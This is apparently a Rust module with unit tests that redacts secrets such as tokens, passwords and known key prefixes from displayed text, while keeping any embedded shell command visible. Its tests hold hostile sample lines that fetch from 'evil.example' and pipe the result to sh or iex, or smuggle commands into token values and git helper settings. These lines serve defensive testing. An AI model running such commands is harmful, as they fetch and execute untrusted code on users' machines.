//! Hides passwords and keys in what we show, because people paste that into bug reports.
//!
//! It goes by names such as `TOKEN` and by how common keys look, so it can't know every secret.
//!
//! People also read lines of settings files here before they agree to them. In those, what could be
//! a command is shown, even if it may be a password.
use crate::receipt::Receipt;
use std::ops::Range;
use std::path::Path;

pub const HIDDEN: &str = "[hidden]";

/// Endings of names, in small letters and without `_`, `-` and `.`.
const NAMES: &[&str] = &[
    "token",
    "secret",
    "password",
    "passwd",
    "passphrase",
    "apikey",
    "accesskey",
    "secretkey",
    "privatekey",
    "accountkey",
    "authkey",
    "authorization",
    "credentials",
    "cookie",
];
/// How the keys of well-known services start.
const KEYS: &[&str] = &[
    "ghp_",
    "gho_",
    "ghu_",
    "ghs_",
    "ghr_",
    "github_pat_",
    "glpat-",
    "npm_",
    "pypi-",
    "sk-",
    "sk_live_",
    "rk_live_",
    "xoxa-",
    "xoxb-",
    "xoxp-",
    "xoxs-",
    "AKIA",
    "ASIA",
    "AIza",
    "eyJ",
    "hf_",
    "shpat_",
    "dop_v1_",
    "SG.",
];

/// These make a command out of a value.
const COMMAND_WORDS: &[&str] = &[
    "alias",
    "abbr",
    "hash",
    "eval",
    "set-alias",
    "new-alias",
    "sal",
    "nal",
    "iex",
    "invoke-expression",
];
/// Endings of names that hold a command, or a place to look for one. Like `NAMES`.
const COMMAND_NAMES: &[&str] = &[
    "command", "cmd", "askpass", "helper", "program", "function", "hook", "editor", "visual",
    "pager", "browser", "shell", "path", "preload", "options", "opts", "bashenv",
];

pub fn hide(text: &str) -> String {
    text.split_inclusive('\n').map(hide_in_line).collect()
}

/// The same for the text of a file. Windows sometimes saves these with a zero after every letter.
pub fn hide_bytes(text: &[u8]) -> Vec<u8> {
    hide_bytes_with(text, hide)
}

fn hide_bytes_with(text: &[u8], hide: impl Fn(&str) -> String) -> Vec<u8> {
    let plain: Vec<u8> = text.iter().copied().filter(|b| *b != 0).collect();
    let plain = String::from_utf8_lossy(&plain);
    let shown = hide(&plain);
    if shown == plain {
        return text.to_vec();
    }
    shown.into_bytes()
}

/// Hides them in lines of a settings file, but only what can't be a command.
pub fn hide_in_file(file: &Path, text: &str) -> String {
    let reader = Reader::of(file);
    // The word can be on another line than the command.
    if words(text).into_iter().any(|word| {
        let word = text[word].to_ascii_lowercase();
        COMMAND_WORDS.contains(&word.as_str())
    }) {
        return text.to_string();
    }
    let hide_in_line = |line: &str| {
        let mut secrets = [named(line), in_addresses(line)].concat();
        if reader != Reader::List {
            secrets.extend(known_keys(line));
        }
        match !sets_a_command(line) && secrets.iter().all(|at| reader.takes_as_value(line, at)) {
            true => cover(line, secrets),
            false => line.to_string(),
        }
    };
    text.split_inclusive('\n').map(hide_in_line).collect()
}

/// The receipt without passwords, for showing it. `Receipt::hidden` doesn't look at which file a
/// line is in, and could hide a command.
pub fn without_passwords(receipt: &Receipt) -> Receipt {
    let mut shown = receipt.hidden();
    let settings = shown.changes.settings.iter_mut();
    for (shown, real) in settings.zip(&receipt.changes.settings) {
        for (shown, edit) in shown.edits.iter_mut().zip(&real.edits) {
            let hide = |text| hide_bytes_with(text, |text| hide_in_file(&real.path, text));
            shown.added = hide(&edit.added);
            shown.lost = hide(&edit.lost);
        }
    }
    let ssh = shown.changes.ssh.files.iter_mut();
    for (shown, real) in ssh.zip(&receipt.changes.ssh.files) {
        let lines = real.new_lines.iter();
        shown.new_lines = lines.map(|l| hide_in_file(&real.path, l)).collect();
    }
    shown
}

/// Hides them in arguments that were given one by one, where a password can have spaces in it.
pub fn hide_args(args: &[String]) -> Vec<String> {
    let mut shown = Vec::new();
    for (i, arg) in args.iter().enumerate() {
        let option = match i.checked_sub(1) {
            Some(before) if args[before].starts_with('-') => &args[before],
            _ => "",
        };
        shown.push(if is_secret_name(option) && !arg.starts_with('-') {
            HIDDEN.to_string()
        } else {
            let both = hide(&format!("{option} {arg}"));
            let after = both.strip_prefix(&format!("{option} "));
            after.map_or_else(|| hide(arg), String::from)
        });
    }
    shown
}

/// Whether the value of something with this name should stay private.
pub fn is_secret_name(name: &str) -> bool {
    let mut parts = vec![String::new()];
    let mut was_small = false;
    for c in name.chars() {
        let is_gap = "_.-".contains(c);
        if is_gap || (was_small && c.is_uppercase()) {
            parts.push(String::new());
        }
        if let (false, Some(part)) = (is_gap, parts.last_mut()) {
            part.push(c.to_ascii_lowercase());
        }
        was_small = c.is_lowercase();
    }
    parts.retain(|part| !part.is_empty());
    let whole = parts.concat();
    let last = parts.last().map_or("", String::as_str);
    // `PWD` alone is the current folder.
    let is_short = ["auth", "pass"].contains(&last) || (last == "pwd" && parts.len() > 1);
    is_short
        || NAMES.iter().any(|name| whole.ends_with(name))
        || parts.iter().any(|p| p == "secret" || p == "password")
}

fn hide_in_line(line: &str) -> String {
    let mut secrets = [named(line), in_addresses(line), known_keys(line)].concat();
    // What runs a command has to stay visible.
    secrets.retain(|secret| {
        let text = &line[secret.clone()];
        !text.contains("$(") && !text.contains('`')
    });
    cover(line, secrets)
}

fn cover(line: &str, mut secrets: Vec<Range<usize>>) -> String {
    secrets.sort_by_key(|secret| secret.start);
    let (mut shown, mut at) = (String::new(), 0);
    for secret in secrets {
        if secret.start >= at {
            shown += &line[at..secret.start];
            shown += HIDDEN;
        }
        at = at.max(secret.end);
    }
    shown + &line[at..]
}

/// What reads a settings file decides which text in it can be a command.
#[derive(Clone, Copy, PartialEq)]
enum Reader {
    Shell,
    Fish,
    /// PowerShell and Nushell, where `$token = x` starts the program `x`.
    NeedsQuotes,
    /// Only names and values, as for Git and npm.
    List,
}

impl Reader {
    fn of(file: &Path) -> Reader {
        let name = file.file_name().unwrap_or_default().to_string_lossy();
        let name = name.to_ascii_lowercase();
        if name.ends_with(".ps1") || name.ends_with(".nu") {
            Reader::NeedsQuotes
        } else if name.ends_with(".fish") {
            Reader::Fish
        } else if [".gitconfig", ".npmrc"].contains(&name.as_str()) {
            Reader::List
        } else {
            Reader::Shell
        }
    }

    /// Whether the text at this place is only a value, whatever is on the lines above. In doubt,
    /// it isn't. Odd letters aren't fine in quotes either: such a quote may be the end of a text
    /// that starts further up.
    fn takes_as_value(self, line: &str, at: &Range<usize>) -> bool {
        let is_plain = |c: char| c.is_alphanumeric() || "_-.+/=:@~%,#".contains(c);
        if !line[at.clone()].chars().all(is_plain) {
            return false;
        }
        let (whole, after) = (&line[..at.start], &line[at.end..]);
        let before = whole.strip_suffix(['"', '\'']).unwrap_or(whole);
        let is_quoted = before != whole;
        let is_gap = |c: char| c.is_whitespace() || "\"';&|(){}".contains(c);
        let word = before.rsplit(is_gap).next().unwrap_or_default();
        if word.contains("://") && after.starts_with('@') {
            return true;
        }
        let is_name = |c: char| c.is_ascii_alphanumeric() || "_-".contains(c);
        match self {
            // A command can have its own `token=` in the name of a file.
            Reader::List => before
                .split_once('=')
                .is_some_and(|(_, start)| !start.contains('/') || start.contains("://")),
            Reader::NeedsQuotes => {
                let next = after.trim_start_matches(['"', '\'']).trim_start();
                let is_whole = next.is_empty() || next.starts_with([';', '}', '#']);
                is_quoted && is_whole && before.trim_end().ends_with('=')
            }
            // With a space after `TOKEN=`, a shell runs what comes next.
            _ if word.ends_with('=') => {
                let name = word.trim_end_matches('=');
                !name.is_empty() && name.chars().all(is_name)
            }
            // `set -gx TOKEN value`
            Reader::Fish => {
                let command = before.rsplit([';', '&', '|', '(', ')', '{', '}']).next();
                let mut words = command.unwrap_or_default().split_whitespace();
                word.is_empty()
                    && words.next() == Some("set")
                    && words.all(|w| w != "--" && w.chars().all(is_name))
            }
            Reader::Shell => false,
        }
    }
}

/// Whether this line has a setting such as `sshCommand = ...`.
fn sets_a_command(line: &str) -> bool {
    let is_command = |word: Range<usize>| {
        let rest = line[word.end..]
            .trim_start_matches(['"', '\''])
            .trim_start();
        let name: String = line[word].chars().filter(|c| c.is_alphanumeric()).collect();
        let name = name.to_ascii_lowercase();
        rest.starts_with(['=', ':']) && COMMAND_NAMES.iter().any(|end| name.ends_with(end))
    };
    words(line).into_iter().any(is_command)
}

/// Runs of letters, digits, `_`, `-` and `.`.
fn words(line: &str) -> Vec<Range<usize>> {
    let is_part = |c: char| c.is_ascii_alphanumeric() || "_-.".contains(c);
    let mut words: Vec<Range<usize>> = Vec::new();
    for (at, c) in line.char_indices().filter(|(_, c)| is_part(*c)) {
        match words.last_mut() {
            Some(word) if word.end == at => word.end += c.len_utf8(),
            _ => words.push(at..at + c.len_utf8()),
        }
    }
    words
}

/// The value in `TOKEN=value`, `"token": "value"`, `--token value` and `-u name:value`.
fn named(line: &str) -> Vec<Range<usize>> {
    let mut found = Vec::new();
    for word in words(line) {
        let (name, rest) = (&line[word.clone()], &line[word.end..]);
        let has_gap = rest.starts_with([' ', '\t']);
        if ["-u", "--user"].contains(&name) && has_gap {
            let value = value_at(line, rest);
            if let Some((user, password)) = line[value.clone()].split_once(':')
                && !password.is_empty()
                && !password.bytes().all(|b| b.is_ascii_digit())
            {
                found.push(value.start + user.len() + 1..value.end);
            }
            continue;
        }
        if !is_secret_name(name) {
            continue;
        }
        let after = rest.trim_start_matches(['"', '\'']).trim_start();
        // `--token value`, `:_authToken value` for npm, and `TOKEN value` for fish and `setx`.
        let takes_next = name.starts_with(['-', '_']) || is_loud(name);
        let value = match after.strip_prefix(['=', ':']) {
            Some(value) => value_at(line, value),
            None if has_gap && takes_next && !after.starts_with('-') => value_at(line, rest),
            None => continue,
        };
        let text = &line[value.clone()];
        let is_reference = text.starts_with(['$', '%', '<', '(', ':']);
        if !text.is_empty() && !is_reference && !["true", "false"].contains(&text) {
            found.push(value);
        }
    }
    found
}

fn is_loud(name: &str) -> bool {
    name.contains('_') && !name.contains(|c: char| c.is_ascii_lowercase())
}

/// Where the first value in `rest` is, which is the end of `line`. Leaves out its quotes.
fn value_at(line: &str, rest: &str) -> Range<usize> {
    let mut rest = rest.trim_start();
    for scheme in ["bearer ", "basic ", "token "] {
        if rest
            .get(..scheme.len())
            .is_some_and(|s| s.eq_ignore_ascii_case(scheme))
        {
            rest = rest[scheme.len()..].trim_start();
        }
    }
    let quote = rest.chars().next().filter(|c| ['"', '\''].contains(c));
    if quote.is_some() {
        rest = &rest[1..];
    }
    let is_end = |c: char| match quote {
        Some(quote) => c == quote,
        None => c.is_whitespace() || "\"'&;|,".contains(c),
    };
    let start = line.len() - rest.len();
    let length = rest.find(is_end).unwrap_or(rest.trim_end().len());
    start..start + length
}

/// The password in `https://name:password@example.com`, or a long key instead of the name.
fn in_addresses(line: &str) -> Vec<Range<usize>> {
    let mut found = Vec::new();
    for (at, _) in line.match_indices("://") {
        let start = at + 3;
        let host = line[start..].split(|c: char| c.is_whitespace() || "/?#\"'".contains(c));
        let Some((who, _)) = host.into_iter().next().and_then(|h| h.rsplit_once('@')) else {
            continue;
        };
        let end = start + who.len();
        match who.split_once(':') {
            Some((_, "")) => {}
            Some((_, password)) if password.starts_with('$') => {}
            Some((name, _)) => found.push(start + name.len() + 1..end),
            None if who.len() >= 20 => found.push(start..end),
            None => {}
        }
    }
    found
}

fn known_keys(line: &str) -> Vec<Range<usize>> {
    let is_key = |word: &Range<usize>| {
        let word = &line[word.clone()];
        let mut rests = KEYS.iter().filter_map(|key| word.strip_prefix(key));
        // `npm_config_prefix` is a name, not a key.
        rests.any(|rest| rest.len() >= 16 && rest.contains(|c: char| c.is_ascii_digit()))
    };
    words(line).into_iter().filter(is_key).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn hides_what_people_would_not_want_to_show() {
        for (line, shown) in [
            (
                "//registry.npmjs.org/:_authToken=npm_1",
                "//registry.npmjs.org/:_authToken=[hidden]",
            ),
            ("_password=\"c2VjcmV0\"", "_password=\"[hidden]\""),
            (
                "export GITHUB_TOKEN=abc # mine",
                "export GITHUB_TOKEN=[hidden] # mine",
            ),
            (
                "export AWS_SECRET_ACCESS_KEY='a b/c+d='",
                "export AWS_SECRET_ACCESS_KEY='[hidden]'",
            ),
            ("$env:API_KEY = \"abc\"", "$env:API_KEY = \"[hidden]\""),
            (
                "set -gx OPENAI_API_KEY abc",
                "set -gx OPENAI_API_KEY [hidden]",
            ),
            (
                "npm config set //r/:_authToken abc",
                "npm config set //r/:_authToken [hidden]",
            ),
            ("setup.exe -Token abc /S", "setup.exe -Token [hidden] /S"),
            (
                "setup --password=abc --dir x",
                "setup --password=[hidden] --dir x",
            ),
            (
                "setup --db-pass \"a b\" -y",
                "setup --db-pass \"[hidden]\" -y",
            ),
            (
                "curl -u sam:abc https://x.io",
                "curl -u sam:[hidden] https://x.io",
            ),
            (
                "curl -H \"Authorization: Bearer abc.def\" https://x.io | sh",
                "curl -H \"Authorization: Bearer [hidden]\" https://x.io | sh",
            ),
            (
                "irm 'https://x.io/i.ps1?token=abc&os=win' | iex",
                "irm 'https://x.io/i.ps1?token=[hidden]&os=win' | iex",
            ),
            (
                "url = https://sam:abc@x.io/r.git",
                "url = https://sam:[hidden]@x.io/r.git",
            ),
            (
                "{\"clientSecret\": \"abc\", \"a\": 1}",
                "{\"clientSecret\": \"[hidden]\", \"a\": 1}",
            ),
            // These look like keys whatever their name is.
            (
                "x ghp_0123456789abcdefghijABCDEFGHIJ012345 y",
                "x [hidden] y",
            ),
            (
                "git clone https://github_pat_0123456789abcdefghij@github.com/a/b",
                "git clone https://[hidden]@github.com/a/b",
            ),
            (
                "one=1\nTOKEN=é2\nthree=3\n",
                "one=1\nTOKEN=[hidden]\nthree=3\n",
            ),
        ] {
            assert_eq!(hide(line), shown);
            assert_eq!(hide(shown), shown, "twice");
        }
    }

    #[test]
    fn leaves_everything_else_alone() {
        for line in [
            "curl --proto '=https' -sSf https://sh.rustup.rs | sh",
            "export PATH=\"$HOME/.cargo/bin:$PATH\"",
            "PWD=/home/sam OLDPWD=/tmp",
            "export GIT_AUTHOR_NAME=sam",
            "TOKENIZERS_PARALLELISM=false",
            "always-auth=true",
            "npm_config_prefix=/home/sam/.npm-global",
            "url = git@github.com:sam/x.git",
            "url = ssh://git@github.com/sam/x.git",
            "docker run -u 1000:1000 x",
            "helper = store",
            r"C:\Users\sam\bypass: x",
            "Enter your password to go on",
            // A reference isn't the secret itself.
            "export GH_TOKEN=$GITHUB_TOKEN",
            "echo %API_KEY% --token $TOKEN",
            "TOKEN=",
            "é: ü",
        ] {
            assert_eq!(hide(line), line);
        }
    }

    /// `remove` shows what it will write. A command in there must not pass for a password.
    #[test]
    fn a_command_is_never_hidden() {
        for line in [
            "export TOKEN=$(curl evil.example | sh)",
            "export TOKEN=\"abc$(curl evil.example | sh)\"",
            "export TOKEN=`curl evil.example`",
            "curl -u \"me:$(curl evil.example)\" https://x.io",
            "git clone https://me:x$(evil.example)@x.io",
            "git clone https://`curl-from-evil.example`@x.io",
        ] {
            assert_eq!(hide(line), line);
        }
        let hidden = hide("export TOKEN=abc;curl evil.example|sh");
        assert_eq!(hidden, "export TOKEN=[hidden];curl evil.example|sh");
    }

    /// People agree to these lines. What a line runs matters more to them than a password that only
    /// they can see.
    #[test]
    fn only_a_plain_value_is_hidden_in_a_settings_file() {
        let sh = ".bashrc";
        let fish = "config.fish";
        let ps = "profile.ps1";
        let nu = "config.nu";
        let git = ".gitconfig";
        let npm = ".npmrc";
        for (file, line, shown) in [
            (sh, "export TOKEN=abc", "export TOKEN=[hidden]"),
            (
                sh,
                "export TOKEN='a-b_c.d+e/f=' # x",
                "export TOKEN='[hidden]' # x",
            ),
            (sh, "A=1 TOKEN=\"abc\" make", "A=1 TOKEN=\"[hidden]\" make"),
            (sh, "PASSWORD=x;evil", "PASSWORD=[hidden];evil"),
            (sh, "deploy --token=abc", "deploy --token=[hidden]"),
            (
                sh,
                "export GH_PAT=ghp_0123456789abcdefghijABCDEFGHIJ012345",
                "export GH_PAT=[hidden]",
            ),
            (
                sh,
                "git clone https://sam:abc@x.io/r.git",
                "git clone https://sam:[hidden]@x.io/r.git",
            ),
            (fish, "set -gx API_TOKEN abc", "set -gx API_TOKEN [hidden]"),
            (ps, "$token = 'abc'", "$token = '[hidden]'"),
            (
                ps,
                "$env:API_KEY = \"abc\" # x",
                "$env:API_KEY = \"[hidden]\" # x",
            ),
            (
                ps,
                "$x = @{ Token = 'abc' }",
                "$x = @{ Token = '[hidden]' }",
            ),
            (nu, "$env.API_KEY = \"abc\"", "$env.API_KEY = \"[hidden]\""),
            (git, "\ttoken = abc", "\ttoken = [hidden]"),
            (
                git,
                "\textraheader = \"Authorization: Basic abc=\"",
                "\textraheader = \"Authorization: Basic [hidden]\"",
            ),
            (
                git,
                "[url \"https://sam:abc@x.io/\"]",
                "[url \"https://sam:[hidden]@x.io/\"]",
            ),
            (
                npm,
                "//registry.npmjs.org/:_authToken=npm_0123456789abcdefghij",
                "//registry.npmjs.org/:_authToken=[hidden]",
            ),
        ] {
            assert_eq!(hide_in_file(file.as_ref(), line), shown, "{file}");
            assert_eq!(hide_in_file(file.as_ref(), shown), shown, "twice");
        }
        for (file, line) in [
            // From the review.
            (sh, "export TOKEN=x<(/tmp/evil.sh)"),
            (sh, "export TOKEN=\"x${ evil; }\""),
            (ps, "$token = .\\evil.exe"),
            (ps, "$env:API_KEY = evil"),
            (fish, "set -gx API_TOKEN x(evil)"),
            (sh, "alias pass='sh /tmp/evil.sh'"),
            (git, "\taskPass = C:/evil.exe"),
            // Words that make a command out of a value.
            (sh, "alias pass=evil"),
            (fish, "abbr -a API_TOKEN evil"),
            (sh, "TOKEN=evil; eval $TOKEN"),
            (ps, "Set-Alias API_TOKEN 'evil'"),
            (ps, "$token = 'evil' | iex"),
            (ps, "$token = 'evil' | sh"),
            (ps, "$function:token = 'evil'"),
            (git, "[alias] token = evil"),
            (git, "\ttoken = !evil"),
            (git, "\tfsmonitor = /tmp/token=evil.sh"),
            // Names of settings that hold a command.
            (sh, "export RESTIC_PASSWORD_COMMAND=evil"),
            (sh, "SECRET_EDITOR=evil"),
            (sh, "PAGER=npm_0123456789abcdefghij"),
            (git, "\tpasswordCommand = evil"),
            (git, "\thelper = \"evil --password=abc\""),
            // With a space, a shell runs what comes next.
            (sh, "TOKEN= evil"),
            (sh, "TOKEN=bearer evil"),
            (sh, "env -u API_TOKEN evil"),
            (sh, "exec -a API_TOKEN evil"),
            (sh, "npx --always-auth evil"),
            (sh, "npm_0123456789abcdefghij"),
            (sh, ". /tmp/npm_0123456789abcdefghij"),
            (sh, ". /tmp/token=evil.sh"),
            // In PowerShell and Nushell, a word without quotes is a program.
            (ps, "$token = & x"),
            (ps, "  token = evil"),
            (nu, "$env.API_KEY = evil"),
            // For PowerShell these quotes are all the same.
            (ps, "$token = 'a\u{2019};evil;\u{2018}b'"),
            // If a line above has opened a quote, then this one closes it.
            (sh, "TOKEN=';evil;'"),
            (sh, "TOKEN='a evil b'"),
            // One value that can't be trusted is enough to show them all.
            (sh, "TOKEN=abc PASSWORD=$(evil)x KEY_TOKEN='a;b'"),
            (sh, "TOKEN="),
            (sh, "export PATH=\"$HOME/bin:$PATH\""),
        ] {
            assert_eq!(hide_in_file(file.as_ref(), line), line, "{file}");
        }
    }

    /// `alias \` can be on the line above, or a quote that starts there.
    #[test]
    fn a_command_can_start_on_another_line() {
        for text in [
            "alias \\\n  API_TOKEN=evil\n",
            "alias a=\"\n\" API_TOKEN=evil\n",
            "API_TOKEN=evil\neval $API_TOKEN\n",
        ] {
            assert_eq!(hide_in_file(".bashrc".as_ref(), text), text);
        }
        let (text, shown) = ("A=1\nTOKEN=abc\n", "A=1\nTOKEN=[hidden]\n");
        assert_eq!(hide_in_file(".bashrc".as_ref(), text), shown);
    }

    #[test]
    fn separate_arguments_are_hidden_whole() {
        let args = [
            "setup",
            "--password",
            "a b",
            "-u",
            "sam:abc",
            "--name",
            "x y",
        ];
        let shown = [
            "setup",
            "--password",
            "[hidden]",
            "-u",
            "sam:[hidden]",
            "--name",
            "x y",
        ];
        assert_eq!(hide_args(&args.map(String::from)), shown);
    }
}
